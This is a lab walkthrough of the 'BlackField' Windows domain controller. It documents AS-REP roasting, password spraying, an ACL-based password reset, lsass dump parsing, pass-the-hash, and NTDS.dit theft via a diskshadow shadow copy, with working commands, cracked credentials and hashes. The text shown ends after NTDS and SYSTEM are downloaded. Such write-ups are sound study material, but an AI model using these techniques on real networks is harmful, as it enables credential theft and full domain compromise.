# BlackField Writeup

## Machine Information

| Machine | BlackField |
|---|---|
| OS | Windows Server 2019 |
| Difficulty | Hard |
| Target | 10.129.229.17 (`DC01.BLACKFIELD.local`) |

> [!Note]
> I enumerated domain users from the guest-readable `profiles$` share, AS-REP roasted `support` to crack `#00^BlackKnight`, used BloodHound's `ForceChangePassword` edge to reset `audit2020`'s password, pulled `lsass.zip` from the `forensic` share and parsed it with `pypykatz` to recover `svc_backup`'s NT hash and `user.txt`, theafter dead ends with local Administrator hive dumps, DCSync, and `robocopy /b` on `root.txtcreated a VSS shadow copy with `diskshadow`, used the `SeBackupPrivilege` PowerShell DLLs to copy the offline NTDS.dit and SYSTEM hive, dumped the domain Administrator hash with `secretsdump.py`, and read `root.txt`.

> [!Note]
> This is my complete walkthrough including the dead ends, retries, and trial-and-error I hit along the way.

---

## Enumeration

### Initial SMB and Port Scan

I set the target IP and checked what unauthenticated SMB would give me. The box announced itself as a domain controller with null authentication enabled and SMB signing required, so I added `BLACKFIELD.local` to `/etc/hosts` and confirmed name resolution with a quick ping.

```bash
export ip="10.129.229.17"
export domain="BLACKFIELD.local"
nxc smb $ip -u '' -p ''
```

```
SMB         10.129.229.17   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:BLACKFIELD.local) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\: 
```

`guest` worked the same way, so I ran a full service scan to see the whole attack surface before deciding where to push.

```bash
sudo nmap -Pn $ip -v -n -sCV --min-rate 1000 > nmap.txt
cat nmap.txt
```

```
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-20 23:32:11Z)
135/tcp  open  msrpc         Microsoft Windows RPC
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: BLACKFIELD.local, Site: Default-First-Site-Name)
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-20T23:32:15
|_  start_date: N/A
|_clock-skew: 6h58m10s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

Classic single-DC layout: DNS, Kerberos, LDAP/GC, SMB, RPC over HTTP, and WinRM. The `clock-skew: 6h58m10s` line looked harmless at the time, but it came back to bite my Kerberos attempts later.

### Guest Shares and Username Harvesting

I listed the shares as `guest` and then tried to browse what looked accessible. `IPC$` gave nothing useful (`NT_STATUS_NO_SUCH_FILE listing \*`), while `profiles$` was readable and held a per-user directory for basically everyone in the domain, plus a few service-specific folders like `audit2020`, `support`, and `svc_backup`.

```bash
nxc smb $ip -u 'guest' -p '' --shares
```

```
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\guest: 
SMB         10.129.229.17   445    DC01             [*] Enumerated shares
SMB         10.129.229.17   445    DC01             Share           Permissions            Remark
SMB         10.129.229.17   445    DC01             -----           -----------            ------
SMB         10.129.229.17   445    DC01             ADMIN$                                 Remote Admin
SMB         10.129.229.17   445    DC01             C$                                     Default share
SMB         10.129.229.17   445    DC01             forensic                               Forensic / Audit share.
SMB         10.129.229.17   445    DC01             IPC$            READ                   Remote IPC
SMB         10.129.229.17   445    DC01             NETLOGON                               Logon server share 
SMB         10.129.229.17   445    DC01             profiles$       READ                   
SMB         10.129.229.17   445    DC01             SYSVOL                                 Logon server share 
```

That `profiles$` directory listing was a ready-made username wordlist. I saved it, stripped the trailing `D` metadata column with `awk`, and got a clean `users.txt` to feed into Kerberos attacks.

```bash
smbclient -N //$ip/profiles$
smb: \> dir
```

```
  .                                   D        0  Wed Jun  3 23:47:12 2020
  ..                                  D        0  Wed Jun  3 23:47:12 2020
  AAlleni                             D        0  Wed Jun  3 23:47:11 2020
  ABarteski                           D        0  Wed Jun  3 23:47:11 2020
  ABekesz                             D        0  Wed Jun  3 23:47:11 2020
  ...
  audit2020                           D        0  Wed Jun  3 23:47:11 2020
  support                             D        0  Wed Jun  3 23:47:12 2020
  svc_backup                          D        0  Wed Jun  3 23:47:12 2020
  ...
```

![Guest Share Listing and profiles$ User Directory Names](./images/user_dir_and_share.png)

```bash
vim user.txt
:%s/\s\+//g
awk -F 'D' '{print $1}' user.txt | head -n 3
awk -F 'D' '{print $1}' user.txt > users.txt
```

```
AAlleni
ABarteski
ABekesz
```

## Initial Foothold

### AS-REP Roasting

With a list of real usernames, I tried `GetNPUsers.py` against the whole set hoping for accounts with `UF_DONT_REQUIRE_PREAUTH`. Most names returned `KDC_ERR_C_PRINCIPAL_UNKNOWN` (stale profile folders from old employees), `svc_backup` had pre-auth properly enabled, but `support` handed back a `$krb5asrep$23$` hash.

```bash
GetNPUsers.py $domain/ -usersfile users.txt -request -dc-ip $ip -outputfile asrep.txt
```

```
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
$krb5asrep$23$support@BLACKFIELD.LOCAL:5ca92db168e540f38b788762291aa754$7b02eb9ab95bf0b3b2f89c0ac6d8b62773f30f376b00513b3179cd77dd4246ef4de42c4c9e8f4187cb765e4c77ac816380e2de2767e368626082f2ccb72a05a7945227f4e70118393b9713cecab8acd49a9dd4d374939245f2088677c889b7354429a262580fbac9b6822e781140b692564619f96e521863d974dc9954173150b2e36f266bd26b519e0edfcd049ec49e76f905394198eca2950f1e0f6328c5147854a6d1f3a6295ef7b209a66317867ea85a7c19bc7d6b66488802b7b58ee4819dedab56b16db6bba97f01a8a70e8e227ed95b7c94f26ba4b0c9141b70a9c3bf157afe8e702f1a9ae7a9598158450ddb78e55c43
[-] User svc_backup doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_C_PRINCIPAL_UNKNOWN(Client not found in Kerberos database)
```

![AS-REP Hash Returned for support](./images/asrep.png)

I threw that AS-REP hash into Hashcat with mode 18200 and rockyou, and it cracked in seconds to `#00^BlackKnight`.

```bash
hashcat -m 18200 -a 0 asrep.txt /opt/rockyou.txt
```

```
$krb5asrep$23$support@BLACKFIELD.LOCAL:5ca92db168e540f38b788762291aa754$7b02...e55c43:#00^BlackKnight

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$support@BLACKFIELD.LOCAL:5ca92db168e5...e55c43
Time.Started.....: Sun Dec 20 23:50:09 2026 (9 secs)
Time.Estimated...: Sun Dec 20 23:50:18 2026 (0 secs)
Guess.Base.......: Feed (/opt/rockyou.txt)
Recovered........: 1/1 (100.00%) Digests, 1 (100.00%) new
Progress.........: 14336007/14344391 (99.94%)
```

![Hashcat Cracking support AS-REP Hash to #00^BlackKnight](./images/cracked.png)

I exported the recovered credentials for the next round of checks.

```bash
export user="support"
export pw="#00^BlackKnight"
```

### What `support` Can Reach and Domain Policy Recon

I verified the password over WinRM and SMB. WinRM rejected `support` (it is not in Remote Management Users), while SMB accepted it and now gave READ on `NETLOGON` and `SYSVOL`.

```bash
nxc winrm $ip -u $user -p $pw || nxc smb $ip -u $user -p $pw --shares
```

```
WINRM       10.129.229.17   5985   DC01             [-] BLACKFIELD.local\support:#00^BlackKnight
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\support:#00^BlackKnight 
SMB         10.129.229.17   445    DC01             [*] Enumerated shares
SMB         10.129.229.17   445    DC01             Share           Permissions            Remark
SMB         10.129.229.17   445    DC01             -----           -----------            ------
SMB         10.129.229.17   445    DC01             NETLOGON        READ                   Logon server share 
SMB         10.129.229.17   445    DC01             profiles$       READ                   
SMB         10.129.229.17   445    DC01             SYSVOL          READ                   Logon server share 
```

I ran the usual NetExec SYSVOL modules (`gpp_password`, `gpp_autologin`, `enum_ca`) and got no credentials out of them; `enum_ca` was also rejected on LDAP as an unsupported module. `gpp_privileges` was the one that paid off by reading `GptTmpl.inf` from the Default Domain Policy and resolving its privilege assignments through LDAP, which told me exactly who held `SeBackupPrivilege`.

```bash
nxc smb $ip -u $user -p $pw -M gpp_privileges
```

```
GPP_PRIV... 10.129.229.17   445    DC01             [+] Found Default Domain Policy GptTmpl.inf: BLACKFIELD.local/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf
GPP_PRIV... 10.129.229.17   445    DC01             [+] Privileges extracted from BLACKFIELD.local/Policies/{6AC1786C-016F-11D2-945F-00C04fB984F9}/MACHINE/Microsoft/Windows NT/SecEdit/GptTmpl.inf:
GPP_PRIV... 10.129.229.17   445    DC01             SeBackupPrivilege: Server Operators, Backup Operators, Administrators
GPP_PRIV... 10.129.229.17   445    DC01             SeRestorePrivilege: Server Operators, Backup Operators, Administrators
GPP_PRIV... 10.129.229.17   445    DC01             SeMachineAccountPrivilege: Authenticated Users
GPP_PRIV... 10.129.229.17   445    DC01             SeEnableDelegationPrivilege: Administrators
GPP_PRIV... 10.129.229.17   445    DC01             signature: "$CHICAGO$"
```

Checking the admin count over LDAP immediately marked the accounts worth chasing.

```bash
nxc ldap $ip -u $user -p $pw --admin-count
```

```
LDAP        10.129.229.17   389    DC01             [+] BLACKFIELD.local\support:#00^BlackKnight 
LDAP        10.129.229.17   389    DC01             Administrator
LDAP        10.129.229.17   389    DC01             krbtgt
LDAP        10.129.229.17   389    DC01             svc_backup
```

![LDAP AdminCount Showing Administrator, krbtgt, and svc_backup](./images/admin_count.png)

A delegation check showed only `DC01$` as trusted for delegation, and a password spray of `#00^BlackKnight` against `users.txt` worked for a long run of accounts (all flagged `(Guest)`) before `STATUS_ACCESS_DENIED` showed up from `ASischo` onward. That pattern fit a domain-wide password reset after an incident.

```bash
nxc ldap $ip -u $user -p $pw --trusted-for-delegation
```

```
LDAP        10.129.229.17   389    DC01             [+] BLACKFIELD.local\support:#00^BlackKnight 
LDAP        10.129.229.17   389    DC01             DC01$
```

```bash
nxc smb $ip -u users.txt -p $pw --continue-on-success
```

```
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\AAlleni:#00^BlackKnight (Guest)
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\ABarteski:#00^BlackKnight (Guest)
...
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\AShadaia:#00^BlackKnight (Guest)
SMB         10.129.229.17   445    DC01             [-] BLACKFIELD.local\ASischo:#00^BlackKnight STATUS_ACCESS_DENIED 
```

### Kerberoasting Dead End and Clock Skew

i tried to Kerberoast with the `support` credentials, but `ntpdate -u $ip` failed with "no server suitable for synchronization found". I turned off local NTP with `timedatectl set-ntp off` and retried `GetUserSPNs.py`, only to hit `KRB_AP_ERR_SKEW(Clock skew too great)` on every principal, which lined up with the ~7-hour skew Nmap had reported. Kerberos enforces a tight timestamp tolerance, so all ticket-request tooling was effectively blocked until I sidestepped Kerberos entirely and worked over NTLM/LDAP/SMB.

```bash
sudo ntpdate -u $ip && GetUserSPNs.py $domain/$user:"$pw" -request -dc-ip $ip -outputfile kerberoasting.txt -usersfile users.txt 2>/dev/null
sudo timedatectl set-ntp off
GetUserSPNs.py $domain/$user:"$pw" -request -dc-ip $ip -outputfile kerberoasting.txt -usersfile users.txt 2>/dev/null
```

```
21 Dec 00:14:34 ntpdate[79632]: no server suitable for synchronization found
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[-] CCache file is not found. Skipping...
[-] Principal: AAlleni - Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
[-] Principal: ABarteski - Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
[-] Principal: ABekesz - Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
```

### BloodHound Collection and the Path to `audit2020`

I used `bloodyad` to collect a BloodHound dump with `support`'s LDAP access. The graph mapped 315 users, 18 computers, 48 groups, and 2 GPOs, and looking at `svc_backup` explained why it was interesting: it sat in `Backup Operators` and `Remote Management Users`, which neatly matched the `SeBackupPrivilege` policy I had just read and the open WinRM port.

```bash
bloodyad --host $ip -u $user -p $pw get bloodhound
```

```
[+] Bloodhound data saved to 20261220T170724_Bloodhound.zip
[+] Found 0 trusts
```

![BloodHound Node for svc_backup Showing Backup Operators and Remote Management Users Membership](./images/dacl_backup.png)

The graph also showed an outbound `ForceChangePassword` edge from `support` to `audit2020`, so I reset `audit2020`'s password with `bloodyad` and confirmed LDAP authentication with the new password. This was the pivot that unlocked the forensic share.

```bash
bloodyad --host $ip -u $user -p $pw set password audit2020 'Password123!'
nxc ldap $ip -u audit2020 -p 'Password123!'
```

```
[+] Password changed successfully!
LDAP        10.129.229.17   389    DC01             [+] BLACKFIELD.local\audit2020:Password123! 
```

![BloodHound ForceChangePassword Edge from support to audit2020](./images/forcechangepw.png)

I set `user2` and `pw2` to the new account and checked what it could touch.

```bash
export user2="audit2020"
export pw2="Password123!"
```

Before moving on, I checked which AD attributes `audit2020` could write and noticed `msDS-AllowedToActOnBehalfOfOtherIdentity` in the list, a potential RBCD surface. There was no obvious machine-account lever to pair it with at that point, so I kept it in mind and followed the much more promising READ permission on `forensic` instead.

```bash
bloodyad --host $ip -u $user2 -p $pw2 get writable --partition DOMAIN --right WRITE --detail | grep -i msds
```

```
msDS-ExternalDirectoryObjectId: WRITE
msDS-cloudExtensionAttribute20: WRITE
...
msDS-GeoCoordinatesAltitude: WRITE
msDS-AllowedToActOnBehalfOfOtherIdentity: WRITE
msDS-FailedInteractiveLogonCountAtLastSuccessfulLogon: WRITE
...
msDS-SupportedEncryptionTypes: WRITE
```

![Writable msDS Attributes Including msDS-AllowedToActOnBehalfOfOtherIdentity](./images/msds.png)

### The Forensic Share and LSA Minidump

As `audit2020`, the `forensic` share ("Forensic / Audit share.") finally became READ. Inside were three directories: `commands_output` with text captures of `net` and network commands, `tools` with Sysinternals/Sleuth Kit/Volatility binaries, and `memory_analysis` with a dozen compressed process dumps including `lsass.zip`.

```bash
nxc smb $ip -u $user2 -p $pw2 --shares
smbclient //$ip/forensic -U $user2%$pw2
smb: \> dir
smb: \> dir commands_output\
smb: \> dir memory_analysis\
```

```
SMB         10.129.229.17   445    DC01             [+] BLACKFIELD.local\audit2020:Password123! 
SMB         10.129.229.17   445    DC01             forensic        READ                   Forensic / Audit share.

  .                                   D        0  Sun Feb 23 20:03:16 2020
  ..                                  D        0  Sun Feb 23 20:03:16 2020
  commands_output                     D        0  Mon Feb 24 01:14:37 2020
  memory_analysis                     D        0  Fri May 29 03:28:33 2020
  tools                               D        0  Sun Feb 23 20:39:08 2020

smb: \> dir commands_output\
  domain_admins.txt                   A      528  Sun Feb 23 20:00:19 2020
  domain_groups.txt                   A      962  Sun Feb 23 19:51:52 2020
  domain_users.txt                    A    16454  Sat Feb 29 05:32:17 2020
  firewall_rules.txt                  A   518202  Sun Feb 23 19:53:58 2020
  ipconfig.txt                        A     1782  Sun Feb 23 19:50:28 2020
  netstat.txt                         A     3842  Sun Feb 23 19:51:01 2020
  route.txt                           A     3976  Sun Feb 23 19:53:01 2020
  systeminfo.txt                      A     4550  Sun Feb 23 19:56:59 2020
  tasklist.txt                        A     9990  Sun Feb 23 19:54:29 2020

smb: \> dir memory_analysis\
  conhost.zip                         A 37876530  Fri May 29 03:25:36 2020
  ctfmon.zip                          A 24962333  Fri May 29 03:25:45 2020
  ...
  lsass.zip                           A 41936098  Fri May 29 03:25:08 2020
  ...
```

![audit2020 Share Access and forensic Directory Contents](./images/forensic_share.png)

I pulled the `.txt` captures with `spider_plus`, converted their UTF-16LE encoding with `dos2unix`, and read the domain admin list and local user list. `domain_admins.txt` showed only `Administrator`, and `domain_users.txt` listed local accounts `krbtgt`, `lydericlefebvre`, and `support`.

```bash
nxc smb $ip -u $user2 -p $pw2 -M spider_plus -o EXCLUDE_FILTER=print$,ipc$,NETLOGON,SYSVOL,profiles$ DOWNLOAD_FLAG=True MAX_FILE_SIZE=518202 OUTPUT_FOLDER=. EXCLUDE_EXTS=exe,zip
dos2unix *.txt
cat domain_admins.txt domain_groups.txt domain_users.txt | grep -vi BLACKFIELD
```

```
dos2unix: converting UTF-16LE file domain_admins.txt to UTF-8 Unix format...
dos2unix: converting UTF-16LE file domain_groups.txt to UTF-8 Unix format...
dos2unix: converting UTF-16LE file domain_users.txt to UTF-8 Unix format...
...
Group name     Domain Admins
Comment        Designated administrators of the domain

Members
-------------------------------------------------------------------------------
Administrator       Ipwn3dYourCompany     
The command completed successfully.

Group Accounts for \\DC01
-------------------------------------------------------------------------------
*Cloneable Domain Controllers
*DnsUpdateProxy
*Domain Admins
...
*Protected Users
...
User accounts for \\DC01
-------------------------------------------------------------------------------
krbtgt                   lydericlefebvre          support                  
The command completed successfully.
```

![dos2unix Conversion and Domain Admin and User List Contents](./images/dos2unix.png)

The real prize was `memory_analysis\lsass.zip`. I grabbed it with an increased SMB timeout, bumped `iosize` to speed up the transfer, and unzipped it to a 143 MB `lsass.DMP`. Although the share also shipped Volatility, I went straight to pypykatz on the raw minidump since it parses LSA credential material directly without needing to build a matching profile.

```bash
smbclient //$ip/forensic -U $user2%$pw2 -t 120
smb: \> cd memory_analysis
smb: \memory_analysis\> iosize 8192
smb: \memory_analysis\> get lsass.zip
smb: \memory_analysis\> exit
> ls
> wc -c lsass.zip
> unzip -l lsass.zip
```

```
getting file \memory_analysis\lsass.zip of size 41936098 as lsass.zip (1401.4 KiloBytes/sec) (average 1401.4 KiloBytes/sec)
41936098 lsass.zip
Archive:  lsass.zip
  Length      Date    Time    Name
---------  ---------- -----   ----
143044222  2020-02-23 11:02   lsass.DMP
---------                     -------
143044222                     1 file
```

![Downloading and Unzipping lsass.zip to lsass.DMP](./images/smb_get.png)

Parsing the minidump with `pypykatz` and filtering for `svc` gave me the domain backup account's NT hash `9658d1d1dcd9250115e2205d9f48400d` (plus its Kerberos AES keys), which was a clean pass-the-hash credential.

```bash
pypykatz lsa minidump lsass.DMP > lsass.txt
cat lsass.txt | grep -i svc -A 10
```

```
username svc_backup
domainname BLACKFIELD
logon_server DC01
logon_time 2020-02-23T18:00:03.423728+00:00
sid S-1-5-21-4194615774-2175524697-3563712290-1413
luid 406458
	== MSV ==
		Username: svc_backup
		Domain: BLACKFIELD
		LM: NA
		NT: 9658d1d1dcd9250115e2205d9f48400d
		SHA1: 463c13a9a31fc3252c68ba0a44f0221626a33e5c
		DPAPI: a03cd8e9d30171f3cfe8caad92fef62100000000
	== Kerberos ==
		Username: svc_backup
		Domain: BLACKFIELD.LOCAL
		AES128 Key: 9658d1d1dcd9250115e2205d9f48400d
		AES256 Key: 20a3e879a3a0ca4f51db1e63514a27ac18eef553d8f30c29805c398c97599e91
```

![pypykatz Extracting svc_backup NT and Kerberos Keys from lsass.DMP](./images/pypykatz.png)

I stored that NT hash as `$NT` for pass-the-hash authentication.

```bash
export NT="9658d1d1dcd9250115e2205d9f48400d"
```

The hash worked immediately: `nxc winrm` reported `(Pwn3d!)` for `svc_backup`, and an `evil-winrm-py` session landed on the DC. I read the user flag from `svc_backup`'s desktop and checked `whoami /priv`, which confirmed `SeBackupPrivilege` and `SeRestorePrivilege` were both enabled, exactly as the GPO and BloodHound had indicated.

```bash
nxc winrm $ip -u svc_backup -H $NT
evil-winrm-py -i $ip -u svc_backup -H $NT
```

```
WINRM       10.129.229.17   5985   DC01             [+] BLACKFIELD.local\svc_backup:9658d1d1dcd9250115e2205d9f48400d (Pwn3d!)
[*] Connecting to '10.129.229.17:5985' as 'svc_backup'
evil-winrm-py PS C:\Users\svc_backup\Documents> type ../Desktop\user.txt
3920bb317a0bef51027e2852be64b543
evil-winrm-py PS C:\Users\svc_backup\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

![WinRM as svc_backup, User Flag, and Enabled SeBackupPrivilege](./images/winrm.png)

## Privilege Escalation

### Saving Registry Hives and Chasing the Local Administrator Hash

Since `SeBackupPrivilege` was enabled, I saved the `SYSTEM` and `SAM` hives into a temporary directory under `svc_backup`'s Documents folder and downloaded both to extract local account hashes offline.

```powershell
mkdir temp
cd temp
reg save hklm\system C:\Users\svc_backup\Documents\temp\system.hive
reg save hklm\sam C:\Users\svc_backup\Documents\temp\sam.hive
dir
download sam.hive
download system.hive
```

```
The operation completed successfully.
The operation completed successfully.

    Directory: C:\Users\svc_backup\Documents\temp

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/20/2026   7:20 PM          45056 sam.hive
-a----       12/20/2026   7:20 PM       17596416 system.hive

[+] File downloaded successfully and saved as: /home/wakamiya/VirtualLab/HTB/BlackField/shares/sam.hive
[+] File downloaded successfully and saved as: /home/wakamiya/VirtualLab/HTB/BlackField/shares/system.hive
```

![Saving and Downloading sam.hive and system.hive with SeBackupPrivilege](./images/restore_privilege.png)

`secretsdump.py` decrypted the boot key offline and recovered the local `Administrator` NTLM hash `67ef902eae0d740df6257f273de75051`.

```bash
secretsdump.py -sam sam.hive -system system.hive LOCAL
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x73d83e56de8961ca9f243e1a49638393
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:67ef902eae0d740df6257f273de75051:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Cleaning up... 
```

![Offline SAM Hash Recovery Showing Local Administrator Hash](./images/admin_hash.png)

That local `Administrator` hash turned out to be a dead end. WinRM rejected it with "Failed to authenticate the user Administrator with ntlm", and both `getTGT.py` variants failed pre-authentication with `KDC_ERR_PREAUTH_FAILED`, which made sense once I compared it against the domain `Administrator` account discovered later this hash belonged to the DC's local SAM, not the domain account. I also tried another `Administrator` hash (`7f1e4ff8c6a8e6b6fcae2d9c0572cd62`) over WinRM and got the same NTLM authentication failure.

```bash
evil-winrm-py -i $ip -u Administrator -H '67ef902eae0d740df6257f273de75051'
getTGT.py $domain/Administrator@BLACKFIELD.local -hashes aad3b435b51404eeaad3b435b51404ee:67ef902eae0d740df6257f273de75051 -dc-ip $ip
getTGT.py BLACKFIELD.local/Administrator -hashes aad3b435b51404eeaad3b435b51404ee:67ef902eae0d740df6257f273de75051 -dc-ip $ip
evil-winrm-py -i $ip -u Administrator -H 7f1e4ff8c6a8e6b6fcae2d9c0572cd62
```

```
[*] Connecting to '10.129.229.17:5985' as 'Administrator'
[-] Failed to authenticate the user Administrator with ntlm
Kerberos SessionError: KDC_ERR_PREAUTH_FAILED(Pre-authentication information was invalid)
Kerberos SessionError: KDC_ERR_PREAUTH_FAILED(Pre-authentication information was invalid)
[*] Connecting to '10.129.229.17:5985' as 'Administrator'
[-] Failed to authenticate the user Administrator with ntlm
```

I then tried to pull the domain `Administrator` hash directly with DCSync as `svc_backup`, but DRSUAPI timed out. Adding `-use-vss` first collided with `-just-dc-user`, and then without that filter failed with `rpc_s_access_denied`, so remote NTDS extraction was off the table too.

```bash
secretsdump.py -hashes :9658d1d1dcd9250115e2205d9f48400d BLACKFIELD.LOCAL/svc_backup@$ip -just-dc-user Administrator
secretsdump.py -hashes :9658d1d1dcd9250115e2205d9f48400d BLACKFIELD.LOCAL/svc_backup@DC01.BLACKFIELD.LOCAL -dc-ip $ip -target-ip $ip -just-dc-user Administrator -use-vss
secretsdump.py -hashes :9658d1d1dcd9250115e2205d9f48400d BLACKFIELD.LOCAL/svc_backup@DC01.BLACKFIELD.LOCAL -dc-ip $ip -target-ip $ip -use-vss
```

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
[-] Could not connect: timed out
[*] Something went wrong with the DRSUAPI approach. Try again with -use-vss parameter
[-] -just-dc-user switch is not supported in VSS mode nor WMI VSS mode
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
```

### Reading the Administrator's Desktop with `robocopy /b`

Since `SeBackupPrivilege` lets a process open files for backup access even when the DACL denies normal reads, I went back into WinRM as `svc_backup` and tried `robocopy /b` against `C:\Users\Administrator\Desktop\`. It copied `desktop.ini` and `notes.txt`, but `root.txt` (32 bytes) still failed with `ERROR 5 Access is denied` even on the automatic retry. The `notes.txt` file explained why = after the earlier compromise, passwords were rotated, `krbtgt` was reset twice, and the audit report was encrypted on the desktop as `root.txt`.

```powershell
robocopy /b C:\Users\Administrator\Desktop\ C:\programdata
cat notes.txt
```

```
    New File  		     282	desktop.ini
100%  
    New File  		     447	notes.txt
100%  
    New File  		      32	root.txt
2026/12/20 19:59:41 ERROR 5 (0x00000005) Copying File C:\Users\Administrator\Desktop\root.txt
Access is denied.
Waiting 30 seconds... Retrying...
    New File  		      32	root.txt
2026/12/20 20:00:11 ERROR 5 (0x00000005) Copying File C:\Users\Administrator\Desktop\root.txt
Access is denied.

Mates,

...
- change every passwords -- Done.
- change krbtgt password twice -- Done.
- disable auditor's account (audit2020) -- KO.
- use nominative domain admin accounts instead of this one -- KO.

...

- Mike.

PS: Because the audit report is sensitive, I have encrypted it on the desktop (root.txt)
```

![robocopy /b Copying notes.txt but Failing with Access Denied on root.txt](./images/robocopy_failed.png)

The note listed the auditors' post-compromise recommendations (password rotation and double `krbtgt` reset done, disabling `audit2020` and switching to nominative domain admin accounts both marked `KO`) and said they would probably have to "backup & restore things later". I read that as a hint to stop fighting `root.txt`'s ACL and go after the domain `Administrator` credentials via a backup instead.

### VSS Shadow Copy and NTDS Extraction

My first Diskshadow script written with `echo` redirected into `dsh.txt` did not expose a usable drive, so I rewrote the same commands as an ASCII file with PowerShell's `Set-Content`. I also uploaded the two `SeBackupPrivilege` helper DLLs (`SeBackupPrivilegeCmdLets.dll` and `SeBackupPrivilegeUtils.dll`) into `C:\windows\temp` first. Running `diskshadow /s` created a persistent shadow copy of `C:` and exposed it as `H:\`, which gave me a consistent snapshot of `h:\windows\ntds\ntds.dit` (18,874,368 bytes) without touching the locked live database.

```powershell
upload SeBackupPrivilegeCmdLets.dll
upload SeBackupPrivilegeUtils.dll
'set context persistent nowriters','add volume c: alias temp','create','expose %temp% h:','exit' | Set-Content C:\windows\temp\dsh.txt -Encoding ASCII
diskshadow /s C:\windows\temp\dsh.txt
Get-PSDrive -PSProvider FileSystem
dir h:\windows\ntds\ntds.dit
```

```
[+] File uploaded successfully as: C:\windows\temp\SeBackupPrivilegeCmdLets.dll
[+] File uploaded successfully as: C:\windows\temp\SeBackupPrivilegeUtils.dll
-> set context persistent nowriters
-> add volume c: alias temp
-> create
Alias temp for shadow ID {189a8108-9349-4711-9105-270c497cb6cd} set as environment variable.
		- Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
-> expose %temp% h:
-> %temp% = {189a8108-9349-4711-9105-270c497cb6cd}
The shadow copy was successfully exposed as h:\.
-> exit

Name           Used (GB)     Free (GB) Provider      Root                                                CurrentLocation
----           ---------     --------- --------      ----                                                ---------------
C                                      FileSystem    C:\                                                    windows\temp
H                                      FileSystem    H:\                                                                

    Directory: H:\windows\ntds

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/20/2026   3:24 PM       18874368 ntds.dit
```

A plain `Copy-Item` from the shadow copy would still be blocked by the original file's ACL, so I imported the helper modules and used `Copy-FileSeBackupPrivilege`, which opens the source with `FILE_FLAG_BACKUP_SEMANTICS` under `SeBackupPrivilege`. That copied both `h:\windows\ntds\ntds.dit` and `h:\windows\system32\config\SYSTEM` into `C:\windows\temp`, and I downloaded both.

```powershell
Import-Module .\SeBackupPrivilegeCmdLets.dll
Import-Module .\SeBackupPrivilegeUtils.dll
Copy-FileSeBackupPrivilege h:\windows\ntds\ntds.dit C:\windows\temp\NTDS -Overwrite
Copy-FileSeBackupPrivilege h:\windows\system32\config\SYSTEM C:\windows\temp\SYSTEM -Overwrite
ls
download NTDS
download SYSTEM
```

```
    Directory: C:\windows\temp

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----       12/21/2026   1:23 AM            609 2026-12-21_1-23-55_DC01.cab
-a----       12/21/2026   1:23 AM             92 dsh.txt
-a----       12/20/2026   3:54 PM         218154 MpCmdRun.log
-a----       12/21/2026   1:25 AM       18874368 NTDS
-a----       12/21/2026   1:18 AM          12288 SeBackupPrivilegeCmdLets.dll
-a----       12/21/2026   1:18 AM          16384 SeBackupPrivilegeUtils.dll
-a----       12/20/2026   3:25 PM            102 silconfig.log
-a----       12/21/2026   1:25 AM       17825792 SYSTEM

[+] File downloaded successfully and saved as: /home/wakamiya/VirtualLab/HTB/BlackField/NTDS
[+] File downloaded successfully and saved as: /home/wakamiya/VirtualLab/HTB/BlackField/SYSTEM
```

![Importing SeBackupPrivilege DLLs, Copying NTDS and SYSTEM from H:\, and Downloading Them](./images/dll.png)

